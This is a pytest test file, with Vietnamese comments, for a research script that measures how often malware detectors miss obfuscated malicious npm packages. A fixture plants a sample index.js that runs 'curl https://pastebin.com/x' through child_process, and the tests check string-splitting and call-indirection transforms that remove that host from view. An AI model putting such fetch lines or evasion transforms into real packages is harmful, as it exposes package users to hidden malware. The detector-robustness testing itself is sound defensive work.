"""Kiem tra scripts/run_robustness.py: tao cap mau va ghep ty le ne phat hien (T55)."""

import hashlib
import importlib.util
import io
import json
import re
import tarfile
from pathlib import Path

import pytest

from kltn.data.archive import ArchiveFile, read_archive

_ROOT = Path(__file__).resolve().parents[2]
_spec = importlib.util.spec_from_file_location("run_robustness", _ROOT / "scripts/run_robustness.py")
rr = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(rr)


def _targz(members: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        for name, data in members.items():
            info = tarfile.TarInfo(f"package/{name}")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


@pytest.fixture
def base(tmp_path):
    archive = tmp_path / "pkg.tgz"
    archive.write_bytes(_targz({
        "package.json": b'{"name": "a", "version": "1", "main": "index.js"}',
        "index.js": b'const cp = require("child_process");\ncp.execSync("curl https://pastebin.com/x");\n',
    }))
    jobs = tmp_path / "jobs.json"
    jobs.write_text(json.dumps([{
        "sample_id": "npm:a@1", "ecosystem": "npm", "package": "a", "version": "1",
        "archive_path": str(archive), "sha256": hashlib.sha256(archive.read_bytes()).hexdigest(),
        "label": "malicious"}]), encoding="utf-8")
    _write_split(tmp_path / "split.csv", {"npm:a@1": ("malicious", "val")})
    return tmp_path, jobs, archive


def _write_split(path, rows):
    path.write_text("sample_id,ecosystem,label,date,cluster_id,split\n" + "".join(
        f"{sid},{sid.split(':')[0]},{label},2026-01-01,c,{part}\n"
        for sid, (label, part) in rows.items()), encoding="utf-8")


def _build(tmp_path, *extra, part="val"):
    return rr.main(["build", "--jobs", str(tmp_path / "jobs.json"), "--split",
                    str(tmp_path / "split.csv"), "--part", part, "--out-dir",
                    str(tmp_path / "out"), *extra])


def test_build_makes_pairs_jobs_and_signal_deltas(base):
    tmp_path, _, _ = base
    out = tmp_path / "out"
    assert _build(tmp_path, "--transforms", "string_split", "call_indirection") == 0

    pairs = rr.read_jsonl(out / "pairs.jsonl")
    assert {p["transform"] for p in pairs} == {"string_split", "call_indirection"}
    split = next(p for p in pairs if p["transform"] == "string_split")
    assert split["sha256_before"] != split["sha256_after"] and split["changes"] >= 1

    job_rows = json.loads((out / "jobs_string_split.json").read_text())
    arc = Path(job_rows[0]["archive_path"])
    assert arc.exists()
    assert hashlib.sha256(arc.read_bytes()).hexdigest() == job_rows[0]["sha256"]
    content = read_archive(arc)
    index = content.get("index.js")
    assert index is not None and "pastebin.com" not in index.text()

    signals = (out / "static_signals.csv").read_text(encoding="utf-8")
    assert "n_suspicious_hosts_before" in signals and "n_suspicious_hosts_after" in signals
    config = json.loads((out / "build_config.json").read_text())
    assert config["base_samples"] == 1 and config["transforms"] == ["string_split",
                                                                     "call_indirection"]


def test_archive_keeps_names_that_are_too_long_for_ustar(tmp_path):
    # Loi cu: cloud-datasets@9.9.9 va mistralai@2.4.6 lam build dung voi "name is too long".
    long_name = "docs/" + "x" * 120 + ".py"  # USTAR chi cho 100 ky tu sau dau / cuoi cung
    files = [ArchiveFile("setup.py", 2, b"a\n"), ArchiveFile(long_name, 2, b"b\n"),
             ArchiveFile("end.py", 2, b"c\n")]
    out = tmp_path / "pkg.tar.gz"
    assert rr.write_targz(files, "pkg-1", out) == rr.sha256_file(out)

    content = read_archive(out)
    assert not content.error
    assert {f.path: f.data for f in content.files} == {f.path: f.data for f in files}
    with tarfile.open(out) as tar:  # chi file ten dai co header PAX
        assert [bool(m.pax_headers) for m in tar.getmembers()] == [False, True, False]


def test_build_makes_a_run_dir_the_guarddog_driver_accepts(base):
    # Loi cu: jobs thieu batch va source_label, khong co config.json, nen driver dung ngay goi dau.
    tmp_path, _, _ = base
    assert _build(tmp_path, "--transforms", "identity") == 0
    run = tmp_path / "out/guarddog/out-identity"
    (job,) = json.loads((run / "jobs.json").read_text())
    assert job["batch"] == 1 and job["source_label"] == "malicious"

    # Driver dung fcntl nen khong import duoc tren Windows; doc ma nguon de biet no can gi.
    driver = (run / "bootstrap/batch_driver.py").read_text(encoding="utf-8")
    assert f"\nBATCH_SIZE = {rr.GUARDDOG_BATCH}\n" in driver
    copied = re.search(r"job\[key\] for key in \((.*?)\)", driver, re.DOTALL).group(1)
    needed = set(re.findall(r"'(\w+)'", copied)) | set(re.findall(r"job\[['\"](\w+)['\"]\]", driver))
    assert {"batch", "source_label"} <= needed <= set(job)

    config = json.loads((run / "config.json").read_text())
    for name, path in (("jobs", "jobs.json"), ("worker", "bootstrap/scan_worker.py"),
                       ("driver", "bootstrap/batch_driver.py")):
        assert config[f"{name}_sha256"] == rr.sha256_file(run / path)


def test_build_does_not_overwrite_a_scanned_run(base):
    tmp_path, _, _ = base
    assert _build(tmp_path) == 0
    (tmp_path / "out/guarddog/out-identity/batches").mkdir()
    assert _build(tmp_path) == 2


def test_build_skips_a_hash_mismatch(base):
    tmp_path, _, archive = base
    archive.write_bytes(_targz({"package.json": b"{}"}))  # khac hash da ghi trong jobs
    out = tmp_path / "out"
    assert _build(tmp_path) == 0
    config = json.loads((out / "build_config.json").read_text())
    assert config["base_samples"] == 0
    assert config["skipped"][0]["reason"] == "archive_hash_mismatch"


def test_build_rejects_an_unregistered_transform(base):
    assert _build(base[0], "--transforms", "rot13") == 2


def test_build_records_the_split_and_includes_the_identity_control(base):
    tmp_path, _, archive = base
    assert _build(tmp_path) == 0
    config = json.loads((tmp_path / "out/build_config.json").read_text())
    assert config["part"] == "val" and config["final"] is False
    assert config["split_sha256"] == rr.sha256_file(tmp_path / "split.csv")
    pair = next(p for p in rr.read_jsonl(tmp_path / "out/pairs.jsonl")
                if p["transform"] == "identity")
    assert pair["changes"] == 0 and pair["split"] == "val"
    (job,) = json.loads((tmp_path / "out/jobs_identity.json").read_text())
    before, after = read_archive(archive), read_archive(Path(job["archive_path"]))
    assert {f.path: f.data for f in before.files} == {f.path: f.data for f in after.files}


def test_build_never_uses_train_and_locks_test(base):
    tmp_path, _, _ = base
    with pytest.raises(SystemExit):
        _build(tmp_path, part="train")
    _write_split(tmp_path / "split.csv", {"npm:a@1": ("malicious", "train"),
                                          "npm:b@1": ("malicious", "val")})
    assert _build(tmp_path) == 2  # goi trong jobs thuoc train
    _write_split(tmp_path / "split.csv", {"npm:a@1": ("malicious", "test")})
    assert _build(tmp_path, part="test") == 2
    assert _build(tmp_path, "--final", part="test") == 0


def test_build_takes_the_label_from_the_split(base):
    tmp_path, _, _ = base
    _write_split(tmp_path / "split.csv", {"npm:a@1": ("benign", "val")})
    assert _build(tmp_path) == 2


@pytest.fixture
def ten(tmp_path):
    """10 goi doc; phep bien doi chi tao cap cho 2 goi, va chi sua goi dau."""
    names = [f"npm:p{i}@1" for i in range(10)]
    _write_split(tmp_path / "split.csv", {n: ("malicious", "val") for n in names}
                 | {"npm:t@1": ("malicious", "train")})
    rr._write_jsonl(tmp_path / "pairs.jsonl", [
        {"sample_id": n, "transform": "string_split", "changes": c}
        for n, c in ((names[0], 3), (names[1], 0))])
    rr._write_jsonl(tmp_path / "before.jsonl",
                    [{"sample_id": n, "status": "malicious"} for n in names])
    return tmp_path, names


def _evaluate(tmp_path, after, method="ml", before="before.jsonl", transform="string_split"):
    code = rr.main(["evaluate", "--split", str(tmp_path / "split.csv"), "--pairs",
                    str(tmp_path / "pairs.jsonl"), "--original", f"ml={tmp_path / before}",
                    "--transformed", f"{method}:{transform}={tmp_path / after}",
                    "--out-dir", str(tmp_path / "out")])
    if code:
        return code
    (row,) = json.loads((tmp_path / "out/evasion_summary.json").read_text())["rows"]
    return row


def test_evaluate_only_counts_packages_that_have_a_pair(ten):
    # Loi cu: 8 goi khong duoc bien doi bi tinh la ne, ty le ne thanh 0,8.
    tmp_path, names = ten
    rr._write_jsonl(tmp_path / "after.jsonl",
                    [{"sample_id": n, "status": "malicious"} for n in names[:2]])
    row = _evaluate(tmp_path, "after.jsonl")
    assert row["samples"] == 2 and row["evaded"] == 0 and row["evasion_rate"] == 0.0


def test_evaluate_counts_a_missing_prediction_as_missed(ten, capsys):
    tmp_path, names = ten
    rr._write_jsonl(tmp_path / "after.jsonl", [{"sample_id": names[1], "status": "malicious"}])
    row = _evaluate(tmp_path, "after.jsonl")
    assert row["evaded"] == 1 and row["evasion_rate"] == 0.5
    assert row["changed_samples"] == 1 and row["changed_evasion_rate"] == 1.0
    assert "1 sau" in capsys.readouterr().err


def test_evaluate_applies_the_selected_guarddog_rule(ten):
    tmp_path, names = ten
    rows = [{"sample_id": n, "status": "inconclusive", "risk_label": risk}
            for n, risk in zip(names[:2], ("low", "suspicious"), strict=True)]
    rr._write_jsonl(tmp_path / "after.jsonl", rows)
    assert _evaluate(tmp_path, "after.jsonl")["detected_after"] == 1


def test_evaluate_refuses_inputs_that_would_look_like_evasion(ten):
    tmp_path, names = ten
    rr._write_jsonl(tmp_path / "scores.jsonl",
                    [{"sample_id": names[0], "status": "inconclusive", "score": 0.9}])
    assert _evaluate(tmp_path, "scores.jsonl") == 2  # diem ML chua ap nguong
    assert _evaluate(tmp_path, "khong_co.jsonl") == 2
    assert _evaluate(tmp_path, "before.jsonl", method="llm") == 2  # thieu du doan goc
    assert _evaluate(tmp_path, "before.jsonl", transform="identity") == 2  # khong co cap
    rr._write_jsonl(tmp_path / "pairs.jsonl",
                    [{"sample_id": "npm:t@1", "transform": "string_split", "changes": 1}])
    assert _evaluate(tmp_path, "before.jsonl") == 2  # goi train


@pytest.mark.parametrize(("name", "part", "per_group"), [
    ("llm_robustness_test_200.csv", "test", 100), ("llm_robustness_val_20.csv", "val", 10)])
def test_committed_llm_lists_match_the_rule(name, part, per_group):
    """Goi doc cua tap test duoc chot truoc khi chay: chi theo hash, moi cum mot goi."""
    spec = importlib.util.spec_from_file_location("run_llm", _ROOT / "scripts/run_llm.py")
    run_llm = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(run_llm)
    with (_ROOT / "data/manifests/split_v1.csv").open(encoding="utf-8", newline="") as source:
        rows = list(run_llm.csv.DictReader(source))
    listed = run_llm.read_samples(_ROOT / "data/manifests" / name)
    assert listed == [r for r in run_llm.select_samples(rows, part, per_group)
                      if r["label"] == "malicious"]
    assert len(listed) == 2 * per_group
